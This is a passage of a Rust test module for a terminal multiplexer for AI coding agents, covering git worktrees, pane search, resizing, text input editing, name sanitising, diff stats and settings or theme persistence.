        app.modal = Some(Modal::New(NewForm {
            kind: Kind::Custom,
            main: Vec::new(),
            more: false,
            field: 1,
            top: Default::default(),
            name: TextInput::new("fresh-wt"),
            name_touched: false,
            dir: TextInput::new(&planned.display().to_string()),
            folders: Folders::new(repo.clone(), Vec::new(), ""),
            prompt: TextInput::default(),
            worktree: true,
            args: TextInput::new("exec sleep 60"),
            error: None,
            skip_setup: false,
            create: None,
            preview: None,
            review: None,
        }));
        enter(&mut app);
        assert!(app.modal.is_none(), "expected launch, got error: {:?}", error(&app));
        assert!(is_git_worktree(&planned), "created a real git worktree");
        assert_eq!(app.agents.last().unwrap().cwd, planned);

        // 2. A missing folder outside `.trix/worktrees/` with worktree on
        //    never offers to create an empty folder and never leaves one behind.
        let outside = std::env::temp_dir().join(format!("trix-wt-outside-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&outside);
        let agent_count = app.agents.len();
        app.modal = Some(worktree_form(&outside, "nope"));
        for _ in 0..2 {
            enter(&mut app);
            assert_eq!(app.agents.len(), agent_count, "a missing worktree folder must not launch an agent");
            let Some(Modal::New(form)) = &app.modal else { panic!("the new agent form must stay open") };
            assert!(form.worktree && form.create.is_none(), "no offer to create a plain folder");
            assert_eq!(form.folders.resolve(&form.dir.text), outside);
            assert!(!outside.exists(), "no empty directory created for worktree mode");
            assert!(draw_at(&mut app, 120, 30).contains("Worktree needs an existing Git folder"));
        }

        for a in &app.agents {
            a.shutdown();
        }
        let _ = std::fs::remove_dir_all(&repo);
        let _ = std::fs::remove_dir_all(&outside);
    }

    #[test]
    fn digit_names_are_refused() {
        assert!(only_digits("1") && only_digits("42"));
        assert!(!only_digits("") && !only_digits("web2") && !only_digits("2web") && !only_digits("-1"));
    }

    #[test]
    fn closing_the_focused_agent_marks_the_next_one_seen() {
        let mut app = test_app();
        for id in 1..=3 {
            let mut a = crate::agent::test_agent(Kind::Claude);
            a.id = id;
            a.set_state(State::Idle, false);
            app.agents.push(a);
        }
        let (first, second, third) = (app.agents[0].id, app.agents[1].id, app.agents[2].id);
        app.agents[1].unseen = true;
        app.agents[2].unseen = true;
        app.focus = 0;
        app.close(first);
        assert_eq!(app.agents[app.focus].id, second, "the next agent is focused");
        assert!(!app.agents[app.focus].unseen, "and is no longer unseen");
        assert!(app.agents.iter().find(|a| a.id == third).unwrap().unseen, "others keep their flag");
        for a in &app.agents {
            a.shutdown();
        }
    }

    #[test]
    fn alt_i_opens_a_mission_form_that_handles_paste_and_small_sizes() {
        let mut app = test_app();
        hit(&mut app, KeyCode::Char('i'), KeyModifiers::ALT);
        assert!(matches!(app.modal, Some(Modal::Missions(_))));
        app.handle(AppEvent::Paste("Build a dashboard".into()));
        let draw = |app: &mut App, w: u16, h:u16| {
            let mut term = ratatui::Terminal::new(ratatui::backend::TestBackend::new(w,h)).unwrap();
            term.draw(|f| crate::ui::draw(f, app)).unwrap();
            term.backend().buffer().content().iter().map(|cell|cell.symbol()).collect::<String>()
        };
        let screen=draw(&mut app,100,30);
        assert!(screen.contains("Build a dashboard") && screen.contains("enter review"));
        draw(&mut app,35,11);
        assert!(app.dialog_hidden.get());
        hit(&mut app,KeyCode::Enter,KeyModifiers::NONE);
        assert!(app.agents.is_empty() && app.pending_names().is_empty());
        hit(&mut app,KeyCode::Esc,KeyModifiers::NONE);
        assert!(app.modal.is_none());
    }

    #[test]
    fn a_new_resize_supersedes_unfinished_background_reflows() {
        let mut app = test_app();
        app.view = View::Focus;
        for _ in 0..3 {
            app.agents.push(crate::agent::test_agent(Kind::Claude));
        }
        let old = app.agents[2].size;
        app.size_focus(101, 29);
        assert_eq!(app.agents[0].size, (101, 29));
        assert_eq!(app.agents[1].size, old);
        app.handle(AppEvent::Resize);
        app.resize_next();
        assert_eq!(app.agents[1].size, old);
        app.size_focus(111, 31);
        app.resize_next();
        assert_eq!(app.agents[1].size, (111, 31));
        assert_eq!(app.agents[2].size, old);
        app.resize_next();
        assert!(!app.resize_pending);
        for a in &app.agents {
            assert_eq!(a.size, (111, 31));
            a.shutdown();
        }
    }

    #[test]
    fn typing_waits_for_output_unless_it_changes_the_view() {
        let mut app = menu_app();
        let key = || AppEvent::Key(KeyEvent::new(KeyCode::Char('x'), KeyModifiers::NONE));
        app.dirty = false;
        app.handle(key());
        assert!(!app.dirty, "nothing to draw before the echo");
        app.handle(AppEvent::Output(1));
        app.handle(key());
        assert!(app.dirty, "another key must not swallow a pending redraw");

        app.dirty = false;
        let term = app.agents[0].term.clone();
        term.lock().selection = Some(Selection::new(SelectionType::Simple, Point::default(), Side::Left));
        app.handle(key());
        assert!(app.dirty && term.lock().selection.is_none());

        let mut p: alacritty_terminal::vte::ansi::Processor = alacritty_terminal::vte::ansi::Processor::new();
        p.advance(&mut *term.lock(), &b"line\r\n".repeat(40));
        app.dirty = false;
        app.handle(AppEvent::Key(KeyEvent::new(KeyCode::PageUp, KeyModifiers::SHIFT)));
        assert!(app.dirty && term.lock().grid().display_offset() > 0);
        app.dirty = false;
        app.handle(key());
        assert!(app.dirty && term.lock().grid().display_offset() == 0);

        app.modal = Some(Modal::Rename(1, TextInput::new("")));
        app.dirty = false;
        app.handle(key());
        assert!(app.dirty && matches!(&app.modal, Some(Modal::Rename(_, t)) if t.text == "x"));
    }

    #[test]
    fn search_keeps_pane_order_and_caps_each_history_separately() {
        let mut app = menu_app();
        let (tx, rx) = std::sync::mpsc::channel();
        app.tx = tx;
        app.agents.reverse();
        let mut p: alacritty_terminal::vte::ansi::Processor = alacritty_terminal::vte::ansi::Processor::new();
        p.advance(&mut *app.agents[0].term.lock(), &b"hit\r\n".repeat(search::PER_AGENT + 1));
        p.advance(&mut *app.agents[1].term.lock(), b"hit last");
        app.modal = Some(Modal::Search(Search { input: TextInput::new("hit"), ..Default::default() }));
        app.refresh_search();
        app.handle(rx.recv_timeout(Duration::from_secs(3)).unwrap());
        let Some(Modal::Search(s)) = &app.modal else { panic!() };
        assert!(s.pending.is_none() && s.capped);
        assert_eq!(s.agents, 2);
        assert_eq!(s.hits.len(), search::PER_AGENT + 1);
        assert!(s.hits[..search::PER_AGENT].iter().all(|h| h.agent == 2));
        assert_eq!(s.hits.last().unwrap().agent, 1);
    }

    #[test]
    fn search_needs_a_visible_query_and_result_before_jumping() {
        let mut app = menu_app();
        app.focus = 1;
        let agent = &app.agents[0];
        let hits = {
            let mut term = agent.term.lock();
            let mut p: alacritty_terminal::vte::ansi::Processor = alacritty_terminal::vte::ansi::Processor::new();
            p.advance(&mut *term, b"target line");
            search::search_term(&term, agent.id, "target", 1)
        };
        assert_eq!(hits.len(), 1);
        app.modal = Some(Modal::Search(Search { input: TextInput::new("target"), hits, agents: 1, ..Default::default() }));
        for h in [8, 9] {
            assert!(draw_at(&mut app, 80, h).contains("Resize to at least"));
            app.handle(AppEvent::Paste("hidden".into()));
            tap(&mut app, KeyCode::Enter);
            assert_eq!(app.focus, 1);
            assert!(matches!(&app.modal, Some(Modal::Search(s)) if s.input.text == "target" && !s.jump_pending));
            assert!(app.hits.dialog.is_empty());
        }
        let shown = draw_at(&mut app, 80, 10);
        assert!(shown.contains("› target") && shown.contains("target line"));
        tap(&mut app, KeyCode::Enter);
        assert_eq!(app.focus, 0);
        assert!(app.modal.is_none());
    }

    #[test]
    fn enter_waits_for_the_current_scan_and_ignores_a_stale_result() {
        let mut app = test_app();
        let (tx, rx) = std::sync::mpsc::channel();
        app.tx = tx;
        app.agents.push(crate::agent::test_agent(Kind::Claude));
        let mut p: alacritty_terminal::vte::ansi::Processor = alacritty_terminal::vte::ansi::Processor::new();
        p.advance(&mut *app.agents[0].term.lock(), b"abc\r\na");
        app.modal = Some(Modal::Search(Search::default()));
        let key = |code| KeyEvent::new(code, KeyModifiers::NONE);
        app.modal_key(key(KeyCode::Char('a')));
        let stale = rx.recv_timeout(Duration::from_secs(3)).unwrap();
        app.modal_key(key(KeyCode::Char('b')));
        app.modal_key(key(KeyCode::Enter));
        app.handle(stale);
        assert!(matches!(&app.modal, Some(Modal::Search(s)) if s.hits.is_empty() && s.jump_pending));
        app.handle(rx.recv_timeout(Duration::from_secs(3)).unwrap());
        assert!(app.modal.is_none());
        assert!(app.agents[0].term.lock().selection.is_some());
        app.agents[0].shutdown();
    }

    #[test]
    fn fast_typing_searches_once_more_when_it_stops() {
        let mut app = test_app();
        app.agents.push(crate::agent::test_agent(Kind::Claude));
        app.modal = Some(Modal::Search(Search::default()));
        for c in "error".chars() {
            app.modal_key(KeyEvent::new(KeyCode::Char(c), KeyModifiers::NONE));
        }
        let first = app.last_search.expect("the first key searches at once");
        assert!(app.search_due.is_some(), "the rest wait for a pause");
        app.run_due_search();
        assert_eq!(app.last_search, Some(first), "not due yet");
        std::thread::sleep(Duration::from_millis(160));
        app.run_due_search();
        assert!(app.search_due.is_none() && app.last_search != Some(first), "ran once typing stopped");

        // Enter jumps with the hits for what's typed, even mid-wait.
        app.modal_key(KeyEvent::new(KeyCode::Char('s'), KeyModifiers::NONE));
        assert!(app.search_due.is_some());
        app.modal_key(KeyEvent::new(KeyCode::Enter, KeyModifiers::NONE));
        assert!(app.search_due.is_none());
        for a in &app.agents {
            a.shutdown();
        }
    }

    #[test]
    fn frames_are_scheduled_for_when_the_picture_changes() {
        let mut app = test_app();
        app.toast = None;
        let mut a = crate::agent::test_agent(Kind::Claude);
        a.set_state(State::Idle, false);
        app.agents.push(a);
        assert_eq!(app.next_frame_change(), None, "nothing moves");
        let until = |app: &App| app.next_frame_change().unwrap().saturating_duration_since(Instant::now());
        app.agents[0].set_state(State::Blocked, false);
        let wait = until(&app);
        assert!(wait <= Duration::from_millis(541), "next blink: {wait:?}");
        // Over a second of blinking, only the blinks are drawn.
        let mut frames = 0;
        let end = Instant::now() + Duration::from_millis(1100);
        while Instant::now() < end {
            std::thread::sleep(until(&app));
            frames += 1;
        }
        assert!((2..=3).contains(&frames), "{frames} frames for a blink every 540 ms");
        app.agents[0].set_state(State::Working, false);
        assert!(until(&app) <= Duration::from_millis(91), "spinner steps every 90 ms");
        app.agents[0].set_state(State::Done, false);
        app.toast("hi", ToastKind::Info);
        let wait = until(&app);
        assert!(wait > Duration::from_millis(3000) && wait <= Duration::from_millis(3201), "the toast fades: {wait:?}");
        for a in &app.agents {
            a.shutdown();
        }
    }

    #[test]
    fn worktree_names_are_safe_folders_and_branches() {
        assert_eq!(worktree_name(".."), "agent");
        assert_eq!(worktree_name("."), "agent");
        assert_eq!(worktree_name("a..b"), "a.b");
        assert_eq!(worktree_name(".hidden."), "hidden");
        assert_eq!(worktree_name("fix.lock"), "fix");
        assert_eq!(worktree_name("v1.2-api"), "v1.2-api");
    }

    #[test]
    fn completion_chime_groups_a_burst_without_extending_the_cooldown() {
        let first = Instant::now();
        assert!(completion_sound_due(None, first));
        assert!(!completion_sound_due(Some(first), first));
        assert!(!completion_sound_due(Some(first), first + Duration::from_millis(1999)));
        assert!(completion_sound_due(Some(first), first + Duration::from_secs(2)));
    }

    fn key(code: KeyCode, m: KeyModifiers) -> KeyEvent {
        KeyEvent::new(code, m)
    }
    fn press(inp: &mut TextInput, code: KeyCode) -> bool {
        inp.key(&key(code, KeyModifiers::NONE))
    }
    fn ctrl(inp: &mut TextInput, c: char) -> bool {
        inp.key(&key(KeyCode::Char(c), KeyModifiers::CONTROL))
    }

    #[test]
    fn text_input_typing_and_cursor() {
        let mut t = TextInput::new("héllo");
        assert_eq!(t.cursor, 5);
        press(&mut t, KeyCode::Left);
        press(&mut t, KeyCode::Left);
        press(&mut t, KeyCode::Char('X'));
        assert_eq!((t.text.as_str(), t.cursor), ("hélXlo", 4));
        press(&mut t, KeyCode::Home);
        press(&mut t, KeyCode::Delete);
        assert_eq!(t.text, "élXlo");
        press(&mut t, KeyCode::Right);
        press(&mut t, KeyCode::Backspace);
        assert_eq!((t.text.as_str(), t.cursor), ("lXlo", 0));
        assert!(!press(&mut t, KeyCode::Backspace), "nothing to delete");
        press(&mut t, KeyCode::End);
        assert!(!press(&mut t, KeyCode::Delete), "nothing after the cursor");
        press(&mut t, KeyCode::Right);
        assert_eq!(t.cursor, 4, "cursor stays in bounds");
        assert!(!press(&mut t, KeyCode::F(2)), "unhandled keys are not consumed");
    }

    #[test]
    fn text_input_ctrl_editing() {
        let mut t = TextInput::new("git commit  -m");
        ctrl(&mut t, 'w');
        assert_eq!(t.text, "git commit  ");
        ctrl(&mut t, 'w');
        assert_eq!(t.text, "git ");
        ctrl(&mut t, 'a');
        assert_eq!(t.cursor, 0);
        ctrl(&mut t, 'e');
        assert_eq!(t.cursor, 4);
        t.cursor = 2;
        ctrl(&mut t, 'u');
        assert_eq!((t.text.as_str(), t.cursor), ("t ", 0));
        assert!(!ctrl(&mut t, 'x'), "ctrl+letter doesn't type the letter");
        assert_eq!(t.text, "t ");
    }

    #[test]
    fn pasted_control_chars_are_dropped() {
        let mut t = TextInput::new("");
        t.insert("a\nb\tc\x1b[2J");
        assert_eq!((t.text.as_str(), t.cursor), ("abc[2J", 6));
    }

    #[test]
    fn slugs() {
        assert_eq!(slug("My Feature!!"), "my-feature");
        assert_eq!(slug("fix/login  bug"), "fix-login-bug");
        assert_eq!(slug("v1.2_rc"), "v1.2_rc");
        assert_eq!(slug("  "), "agent");
        assert_eq!(slug("Ärger"), "rger");
    }

    #[test]
    fn home_paths() {
        let home = std::env::var("HOME").unwrap();
        assert_eq!(tilde(Path::new(&home)), "~");
        assert_eq!(tilde(&Path::new(&home).join("code/x")), "~/code/x");
        assert_eq!(tilde(Path::new(&format!("{home}2/x"))), format!("{home}2/x"), "a sibling of home is not home");
        assert_eq!(tilde(Path::new("/etc")), "/etc");
        assert_eq!(expand("~"), PathBuf::from(&home));
        assert_eq!(expand(" ~/code "), Path::new(&home).join("code"));
        assert_eq!(expand("~bob/x"), PathBuf::from("~bob/x"));
        assert_eq!(expand("/abs"), PathBuf::from("/abs"));
    }

    #[test]
    fn git_shortstat() {
        assert_eq!(parse_shortstat(" 3 files changed, 10 insertions(+), 2 deletions(-)"), (3, 10, 2));
        assert_eq!(parse_shortstat(" 1 file changed, 1 insertion(+)"), (1, 1, 0));
        assert_eq!(parse_shortstat(" 1 file changed, 4 deletions(-)"), (1, 0, 4));
        assert_eq!(parse_shortstat(""), (0, 0, 0));
    }

    #[test]
    fn the_diff_stat_counts_like_git_diff_but_never_writes_the_index() {
        let dir = std::env::temp_dir().join(format!("trix-test-diffstat-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        let run = |args: &[&str]| {
            let ok = Command::new("git")
                .arg("-C")
                .arg(&dir)
                .args(["-c", "user.name=t", "-c", "user.email=t@t", "-c", "commit.gpgsign=false"])
                .args(args)
                .stdout(Stdio::null())
                .stderr(Stdio::null())
                .status()
                .is_ok_and(|s| s.success());
            assert!(ok, "git {args:?}");
        };
        run(&["init", "-q"]);
        for f in ["touched", "edited", "moved"] {
            std::fs::write(dir.join(f), "1\n2\n3\n").unwrap();
        }
        run(&["add", "."]);
        run(&["commit", "-q", "--no-verify", "-m", "init"]);
        // What an agent at work leaves: a file rewritten as it was (only its
        // stat differs, which is what makes `git diff` refresh the index),
        // one edited, one renamed.
        let later = std::time::SystemTime::now() + Duration::from_secs(10);
        std::fs::File::options().write(true).open(dir.join("touched")).unwrap().set_modified(later).unwrap();
        std::fs::write(dir.join("edited"), "1\n2\n3\n4\n").unwrap();
        run(&["mv", "moved", "renamed"]);
        let index = dir.join(".git/index");
        let before = std::fs::metadata(&index).and_then(|m| m.modified()).unwrap();

        let stat = git(&dir, DIFF_STAT).expect("diff-index runs");
        assert_eq!(parse_shortstat(&stat), (2, 1, 0), "the edit, and the rename as one file: {stat}");
        assert_eq!(std::fs::metadata(&index).and_then(|m| m.modified()).unwrap(), before, "the index is left alone");
        let _ = std::fs::remove_dir_all(&dir);
    }

    /// Its submodules' index too: a touched file in one is enough for a plain
    /// `diff-index` to take that index's lock and write it.
    #[test]
    fn the_diff_stat_never_writes_a_submodules_index() {
        let dir = std::env::temp_dir().join(format!("trix-test-subindex-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(dir.join("src")).unwrap();
        let git = |at: &str, args: &[&str]| {
            let out = std::process::Command::new("git")
                .arg("-C")
                .arg(dir.join(at))
                .args(["-c", "protocol.file.allow=always", "-c", "user.name=t", "-c", "user.email=t@t", "-c", "commit.gpgsign=false"])
                .args(args)
                .output()
                .unwrap();
            assert!(out.status.success(), "git {args:?}: {}", String::from_utf8_lossy(&out.stderr));
        };
        git("src", &["init", "-q", "-b", "main"]);
        std::fs::write(dir.join("src/f"), "1\n").unwrap();
        git("src", &["add", "-A"]);
        git("src", &["commit", "-qm", "x"]);
        std::fs::create_dir(dir.join("r")).unwrap();
        git("r", &["init", "-q", "-b", "main"]);
        git("r", &["submodule", "add", "-q", dir.join("src").to_str().unwrap(), "sub"]);
        git("r", &["commit", "-qam", "sub"]);
        let index = dir.join("r/.git/modules/sub/index");
        let state = || (std::fs::read(&index).unwrap(), std::fs::metadata(&index).unwrap().modified().unwrap());
        // Same content, other times: what makes `git status` refresh the index.
        let touch = |secs| {
            let t = std::time::SystemTime::now() + std::time::Duration::from_secs(secs);
            std::fs::File::options().write(true).open(dir.join("r/sub/f")).unwrap().set_modified(t).unwrap();
        };
        touch(10);
        let before = state();
        assert_eq!(diff_of(&dir.join("r")), Some((0, 0, 0)));
        crate::review::load(&dir.join("r")).expect("a review of it");
        assert!(state() == before, "a look and a review leave the submodule's index alone");
        // It can tell: without the flag, diff-index writes it.
        touch(20);
        git("r", &["diff-index", "-M", "--shortstat", "HEAD"]);
        assert!(state() != before, "the control");
        let _ = std::fs::remove_dir_all(&dir);
    }

    fn diff_of(dir: &Path) -> Option<(u32, u32, u32)> {
        diff_at(Path::new(&git(dir, &["rev-parse", "--show-toplevel"])?))
    }

    #[test]
    fn git_poll_shares_subfolders_but_separates_nested_repos_and_linked_worktrees() {
        let dir = repo_with_setup("git-poll");
        let (tree, _, _) = make_worktree(&dir, "other").unwrap();
        let sub = dir.join("src/sub");
        let nested = dir.join("nested");
        std::fs::create_dir_all(&sub).unwrap();
        std::fs::create_dir_all(&nested).unwrap();
        git_out(&nested, &["init", "-q", "-b", "inner"]);
        let mut poll = GitPoll::default();
        let main = poll.info(&dir);
        std::fs::write(sub.join("new"), "new file").unwrap();
        assert_eq!(poll.info(&sub), main);
        assert_eq!(poll.checkouts.len(), 1);
        assert_eq!(poll.info(&nested).0.as_deref(), Some("inner"));
        assert_eq!(poll.info(&tree).0.as_deref(), Some("trix/other"));
        assert_eq!(poll.checkouts.len(), 3);
        assert_ne!(GitPoll::default().info(&sub).1, main.1, "a new cycle sees the new file");
        let _ = std::fs::remove_dir_all(dir);
    }

    #[test]
    fn git_poll_keeps_the_branch_without_a_diff_in_a_bare_repo() {
        let bare = std::env::temp_dir().join(format!("trix-bare-{}.git", std::process::id()));
        std::fs::create_dir(&bare).unwrap();
        git_out(&bare, &["init", "--bare", "-q", "-b", "bare-branch"]);
        assert_eq!(GitPoll::default().info(&bare), (Some("bare-branch".into()), None));
        let _ = std::fs::remove_dir_all(bare);
    }

    #[test]
    fn a_cards_diff_counts_new_files_as_the_review_does() {
        let dir = std::env::temp_dir().join(format!("trix-test-carddiff-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(dir.join("sub")).unwrap();
        let run = |args: &[&str]| {
            let ok = Command::new("git")
                .arg("-C")
                .arg(&dir)
                .args(["-c", "user.name=t", "-c", "user.email=t@t", "-c", "commit.gpgsign=false"])
                .args(args)
                .stdout(Stdio::null())
                .stderr(Stdio::null())
                .status()
                .is_ok_and(|s| s.success());
            assert!(ok, "git {args:?}");
        };
        run(&["init", "-q"]);
        std::fs::write(dir.join("new.rs"), "a\nb\nc\n").unwrap();
        assert_eq!(diff_of(&dir), Some((1, 3, 0)), "no HEAD yet: the untracked file alone");

        std::fs::write(dir.join(".gitignore"), "ignored/\n").unwrap();
        std::fs::write(dir.join("kept"), "1\n2\n").unwrap();
        run(&["add", ".gitignore", "kept"]);
        run(&["commit", "-q", "--no-verify", "-m", "init"]);
        std::fs::write(dir.join("kept"), "1\n").unwrap();
        std::fs::write(dir.join("sub/deep.txt"), "x\ny").unwrap();
        std::fs::write(dir.join("blob.bin"), [1, 0, 2]).unwrap();
        std::fs::create_dir_all(dir.join("ignored")).unwrap();
        std::fs::write(dir.join("ignored/out.log"), "1\n2\n3\n4\n").unwrap();

        let want = (4, 5, 1);
        assert_eq!(diff_of(&dir), Some(want), "the edit, new.rs, sub/deep.txt and blob.bin (no lines); not what's ignored");
        assert_eq!(diff_of(&dir.join("sub")), Some(want), "the whole repository's, from a folder in it");
        let (files, _) = crate::review::load(&dir).unwrap();
        let review = files.iter().fold((files.len() as u32, 0, 0), |(n, a, r), f| (n, a + f.added, r + f.removed));
        assert_eq!(review, want, "what the review shows");
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn base64_vectors() {
        for (i, o) in [("", ""), ("f", "Zg=="), ("fo", "Zm8="), ("foo", "Zm9v"), ("foob", "Zm9vYg=="), ("foobar", "Zm9vYmFy")] {
            assert_eq!(base64(i.as_bytes()), o);
        }
        assert_eq!(base64(&[0xff, 0xfe, 0x00]), "//4A");
    }

    #[test]
    fn broadcast_never_answers_a_prompt() {
        use crate::agent::test_agent;
        let mut a = test_agent(Kind::Claude);
        let cases = [
            (State::Starting, false, false),
            (State::Idle, true, true),
            (State::Working, true, false),
            (State::Blocked, false, false),
            (State::Done, true, true),
            (State::Exited, false, false),
        ];
        for (s, all, waiting) in cases {
            a.set_state(s, true);
            assert_eq!(broadcast_reaches(&a, BroadcastTarget::All), all, "{s:?} all");
            assert_eq!(broadcast_reaches(&a, BroadcastTarget::Waiting), waiting, "{s:?} waiting");
        }
        let mut sh = test_agent(Kind::Shell);
        sh.set_state(State::Idle, true);
        assert!(!broadcast_reaches(&sh, BroadcastTarget::All), "shells are skipped");
        let mut custom = test_agent(Kind::Custom);
        custom.set_state(State::Idle, true);
        assert!(!broadcast_reaches(&custom, BroadcastTarget::All), "a custom command may be bash or ssh: skipped");
        assert!(!broadcast_reaches(&custom, BroadcastTarget::Waiting));
    }

    fn alt(app: &mut App, c: char) {
        app.on_key(KeyEvent::new(KeyCode::Char(c), KeyModifiers::ALT));
    }
    fn tap(app: &mut App, code: KeyCode) {
        app.on_key(KeyEvent::new(code, KeyModifiers::NONE));
    }
    fn settings_of(app: &App) -> Option<&Settings> {
        match &app.modal {
            Some(Modal::Settings(s)) => Some(s),
            _ => None,
        }
    }
    fn picked(app: &App) -> Option<(String, usize)> {
        let p = settings_of(app)?.picker.as_ref()?;
        Some((p.choices[p.sel].name.clone(), p.current))
    }

    #[test]
    fn short_settings_show_the_selected_row_or_block_changes() {
        let mut app = test_app();
        alt(&mut app, ',');
        draw_at(&mut app, 80, 24);
        assert!(draw_at(&mut app, 80, 8).contains("Resize to at least"));
        for _ in 0..5 {
            tap(&mut app, KeyCode::Down);
        }
        tap(&mut app, KeyCode::Right);
        assert!(!app.config.ui.nerd_font && !app.config_path.exists());
        assert!(app.hits.settings_rows.is_empty());
        for row in Row::ALL {
            draw_at(&mut app, 80, 9);
            assert_eq!(app.hits.settings_rows.len(), 1);
            assert_eq!(Row::ALL[app.hits.settings_rows[0].1], row);
            tap(&mut app, KeyCode::Down);
        }
        draw_at(&mut app, 80, 8);
        tap(&mut app, KeyCode::Esc);
        assert!(app.modal.is_none());
    }

    #[test]
    fn settings_change_the_config_and_keep_the_rest() {
        let mut app = test_app();
        let path = app.config_path.clone();
        std::fs::create_dir_all(path.parent().unwrap()).unwrap();
        std::fs::write(&path, "# mine\n[notify]\nbell = true # loud\n").unwrap();
        alt(&mut app, ',');
        assert_eq!(settings_of(&app).map(|s| s.sel), Some(Row::Theme), "alt+, opens them, on the theme");
        // Down to the bell, off with enter.
        while settings_of(&app).is_some_and(|s| s.sel != Row::Bell) {
            tap(&mut app, KeyCode::Down);
        }
        tap(&mut app, KeyCode::Enter);
        assert!(!app.config.notify.bell, "in use now, not a second later");
        assert_eq!(std::fs::read_to_string(&path).unwrap(), "# mine\n[notify]\nbell = false # loud\n");
        assert!(app.toast.is_none(), "{:?}", app.toast.as_ref().map(|t| &t.text));
        // Done off: notify.on keeps the other.
        app.change_setting(Row::NotifyDone, true);
        assert!(app.config.notify.needs_you && !app.config.notify.done);
        assert!(std::fs::read_to_string(&path).unwrap().contains("on = [\"needs-you\"]"));
        // Round the sounds: done is the chime, then the bell; back past
        // the chime is off.
        app.change_setting(Row::SoundDone, true);
        assert_eq!(app.config.sound.done, crate::config::Tone::Builtin(crate::config::Builtin::Bell));
        assert!(std::fs::read_to_string(&path).unwrap().ends_with("[sound]\ndone = \"bell\"\n"));
        app.change_setting(Row::SoundDone, false);
        app.change_setting(Row::SoundDone, false);
        assert_eq!(app.config.sound.done, crate::config::Tone::Off);
        assert!(std::fs::read_to_string(&path).unwrap().ends_with("[sound]\ndone = \"off\"\n"));
        // The watcher reading it back finds nothing new to say.
        app.config_stamp = crate::config::stamp_of(&path);
        app.apply_config(crate::config::parse(&std::fs::read_to_string(&path).unwrap(), Path::new("/")));
        assert!(app.toast.is_none());
        alt(&mut app, ',');
        assert!(app.modal.is_none(), "and alt+, closes them");
        let _ = std::fs::remove_dir_all(path.parent().unwrap());
    }

    #[test]
    fn a_config_with_a_mistake_is_left_alone() {
        let mut app = test_app();
        let path = app.config_path.clone();
        std::fs::create_dir_all(path.parent().unwrap()).unwrap();
        std::fs::write(&path, "[notify\nbell = true\n").unwrap();
        app.open_settings();
        app.change_setting(Row::Bell, true);
        assert!(app.config.notify.bell, "unchanged");
        assert_eq!(std::fs::read_to_string(&path).unwrap(), "[notify\nbell = true\n");
        assert!(app.toast.as_ref().is_some_and(|t| t.text.contains("fix that first")));
        let _ = std::fs::remove_dir_all(path.parent().unwrap());
    }

    #[test]
    fn themes_are_tried_on_and_kept() {
        let mut app = test_app();
        let own = app.theme_path.clone();
        let builtin = app.theme.bg;
        app.open_settings();
        tap(&mut app, KeyCode::Enter);
        assert_eq!(picked(&app), Some(("Your terminal's colors".into(), 0)), "no file of trix's own: none in use");
        tap(&mut app, KeyCode::Down);
        assert_eq!(picked(&app).map(|p| p.0).as_deref(), Some("Catppuccin"));
        assert_eq!(app.theme_source, ThemeSource::File(own.clone()), "tried on: the panes too");
        assert_ne!(app.theme.bg, builtin);
        assert!(!own.exists(), "only tried on");
        tap(&mut app, KeyCode::Esc);
        assert_eq!((app.theme.bg, &app.theme_source), (builtin, &ThemeSource::Builtin), "esc: as it was");
        assert!(settings_of(&app).is_some_and(|s| s.picker.is_none()), "back in the settings");
        // The second, a light one, kept.
        tap(&mut app, KeyCode::Enter);
        tap(&mut app, KeyCode::Down);
        tap(&mut app, KeyCode::Down);
        assert_eq!(picked(&app).map(|p| p.0).as_deref(), Some("Catppuccin Latte"));
        tap(&mut app, KeyCode::Enter);
        let latte = crate::theme::SHIPPED.iter().find(|s| s.0 == "catppuccin-latte").unwrap().2;
        assert_eq!(std::fs::read_to_string(&own).unwrap(), latte);
        assert_eq!(app.theme_source, ThemeSource::File(own.clone()));
        assert!(app.theme_preview.is_none());
        assert_eq!(settings_of(&app).map(|s| s.theme.as_str()), Some("Catppuccin Latte"));
        // Opened again it's the one in use; closing mid-try goes back to it.
        tap(&mut app, KeyCode::Enter);
        assert_eq!(picked(&app), Some(("Catppuccin Latte".into(), 2)));
        let kept = app.theme.bg;
        tap(&mut app, KeyCode::Up);
        assert_ne!(app.theme.bg, kept);
        alt(&mut app, ',');
        assert!(app.modal.is_none());
        assert_eq!(app.theme.bg, kept);
        // None of trix's own: the file goes.
        app.open_settings();
        app.change_setting(Row::Theme, true);
        app.try_theme(0);
        app.keep_theme();
        assert!(!own.exists());
        assert_eq!(app.theme_source, ThemeSource::Builtin);
        let _ = std::fs::remove_dir_all(own.parent().unwrap());
    }

    #[test]
    fn a_theme_list_closed_some_other_way_puts_the_theme_back() {
        let mut app = test_app();
        app.open_settings();
        app.change_setting(Row::Theme, true);
        app.try_theme(3);
        assert_ne!(app.theme_source, ThemeSource::Builtin);
        app.modal = None;
        app.slow_tick();
        assert_eq!(app.theme_source, ThemeSource::Builtin);
    }

    #[test]
    fn the_bottom_bar_is_buttons() {
        let mut app = test_app();
        let mut term = ratatui::Terminal::new(ratatui::backend::TestBackend::new(110, 24)).unwrap();
        term.draw(|f| crate::ui::draw(f, &mut app)).unwrap();
        let &(r, _) = app.hits.hints.iter().find(|(_, a)| *a == Action::Settings).expect("a settings button");
        let buf = term.backend().buffer();
        let said: String = (r.x..r.right()).map(|x| buf[(x, r.y)].symbol().to_string()).collect();
        assert_eq!(said, " alt+,  settings ", "the key and its word");
        click(&mut app, MouseButton::Left, r.x + 3, r.y);
        assert!(settings_of(&app).is_some());
        // In them, a click on a setting changes it, and a click away closes.
        term.draw(|f| crate::ui::draw(f, &mut app)).unwrap();
        let &(row, _) = app.hits.settings_rows.iter().find(|&&(_, i)| Row::ALL[i] == Row::SidebarMini).unwrap();
        click(&mut app, MouseButton::Left, row.x + 4, row.y);
        assert!(app.sidebar_mini);
        click(&mut app, MouseButton::Left, 0, 0);
        assert!(app.modal.is_none());
        let _ = std::fs::remove_dir_all(app.config_path.parent().unwrap());
    }

    #[test]
    fn the_new_settings_write_their_lines() {
        use crate::config::{Paint, Restore};
        let mut app = test_app();
        let path = app.config_path.clone();
        app.open_settings();
        let file = || std::fs::read_to_string(&path).unwrap_or_default();
        app.change_setting(Row::ThemePanes, true);
        assert!(!app.config.theme.panes && file().contains("[theme]\npanes = false\n"));
